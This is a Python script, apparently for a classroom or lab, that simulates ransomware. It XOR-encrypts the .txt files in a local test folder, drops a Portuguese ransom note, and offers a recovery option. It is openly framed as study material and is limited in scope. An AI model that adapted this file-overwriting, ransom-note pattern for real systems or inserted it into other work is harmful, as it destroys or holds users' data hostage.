from pathlib import Path

#diretorio de arquivo de teste
PASTA = Path (__file__).parent / "arquivos_teste"

#chave de simulação
CHAVE = 0x5A

def transformar_arquivo(arquivo):
    dados = arquivo.read_bytes()

    #XOR:transformação para fins de estudo
    resultado = bytes(byte ^ CHAVE for byte in dados)
    
    arquivo.write_bytes(resultado)
  
def criptografar():
    for arquivo in PASTA.glob("*.txt"):
        transformar_arquivo(arquivo)
        print(f"[SIMULADO] arquivo criptografado: {arquivo.name}")
        
    mensagem = """
    ATENÇÃO
    Seus arquivos foram criptografados.
    mensagem de resgate simulado
    use a opção de recuperação do lab
    """
    
    (PASTA / "LEIA-ME.txt").write_text(
        mensagem, encoding="utf-8"
    )
    
    print("\nsimulação concluida")

def descriptografar():
    for arquivo in PASTA.glob("*.txt"):
        if arquivo.name == "LEIA-ME.txt":
           arquivo.unlink()
           continue
        transformar_arquivo(arquivo)
        print(f"[RECUPERADO]{arquivo.name}")
    print("\n arquivo recuperado" )
     
def menu():
    print("\n === RANSOMWARE DE ESTUDO ===")
    print("1-criptografar")
    print("2-recuperar")
    print("0-sair")
    
    opcao = input("\n escolha:")
    
    if opcao == "1":
       criptografar()
    elif opcao =="2":
        descriptografar()
    elif opcao == "0":
        print("laboratorio encerrado")
    else:
         print("invalido")
         
if __name__== "__main__":
   menu()
